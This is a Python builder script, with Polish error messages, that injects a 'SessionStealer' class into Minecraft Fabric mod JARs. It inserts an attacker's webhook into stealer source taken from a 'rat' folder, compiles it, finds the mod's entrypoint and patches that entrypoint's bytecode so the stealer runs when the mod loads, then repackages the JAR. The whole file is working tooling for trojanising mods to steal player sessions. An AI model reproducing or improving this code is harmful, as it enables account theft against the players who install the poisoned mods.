import zipfile
import tempfile
import subprocess
import shutil
import os
import json
from pathlib import Path

def compile_stealer(webhook: str, output_class: Path):
    source = Path(__file__).parent.parent / "rat" / "SessionStealer.java"
    with open(source, "r", encoding="utf-8") as f:
        code = f.read()
    code = code.replace("%%WEBHOOK%%", webhook)

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        java_file = tmp_path / "SessionStealer.java"
        java_file.write_text(code, encoding="utf-8")

        result = subprocess.run(
            ["javac", "--release", "17", str(java_file)],
            cwd=tmp,
            capture_output=True,
            text=True
        )
        if result.returncode != 0:
            raise Exception(f"Kompilacja: {result.stderr}")

        shutil.copy(tmp_path / "SessionStealer.class", output_class)

def find_entrypoint(jar_path: Path):
    with zipfile.ZipFile(jar_path, "r") as zf:
        if "fabric.mod.json" not in zf.namelist():
            raise Exception("Brak fabric.mod.json")
        data = json.loads(zf.read("fabric.mod.json").decode("utf-8"))
        entrypoints = data.get("entrypoints", {})
        for side, method in [("client", "onInitializeClient"), ("main", "onInitialize")]:
            entries = entrypoints.get(side, [])
            if entries:
                first = entries[0]
                class_name = first["value"] if isinstance(first, dict) else first
                return class_name.replace(".", "/"), method
    raise Exception("Nie znaleziono entrypointu")

def wrap_jar(original_jar: Path, webhook: str, output_jar: Path):
    base = Path(__file__).parent.parent
    utils = Path(__file__).parent

    with tempfile.TemporaryDirectory() as tmp:
        tmp_path = Path(tmp)
        extract_dir = tmp_path / "extracted"
        extract_dir.mkdir()

        with zipfile.ZipFile(original_jar, "r") as zf:
            zf.extractall(extract_dir)

        stealer_class = extract_dir / "SessionStealer.class"
        compile_stealer(webhook, stealer_class)

        entry_internal, method_name = find_entrypoint(original_jar)
        target_class = extract_dir / f"{entry_internal}.class"

        if not target_class.exists():
            raise Exception(f"Brak klasy: {entry_internal}")

        patched = tmp_path / "patched.class"
        classpath = os.pathsep.join([
            str(utils),
            str(base / "asm-9.7.jar"),
            str(base / "asm-tree-9.7.jar")
        ])

        result = subprocess.run([
            "java", "-cp", classpath,
            "BytecodeInjector",
            str(target_class),
            str(patched),
            method_name,
            "()V"
        ], capture_output=True, text=True)

        if result.returncode != 0:
            raise Exception(f"Injector: {result.stderr}\n{result.stdout}")

        shutil.copy(patched, target_class)

        with zipfile.ZipFile(output_jar, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, dirs, files in os.walk(extract_dir):
                for file in files:
                    full = Path(root) / file
                    arc = full.relative_to(extract_dir)
                    zf.write(full, arc)

    print("OK")
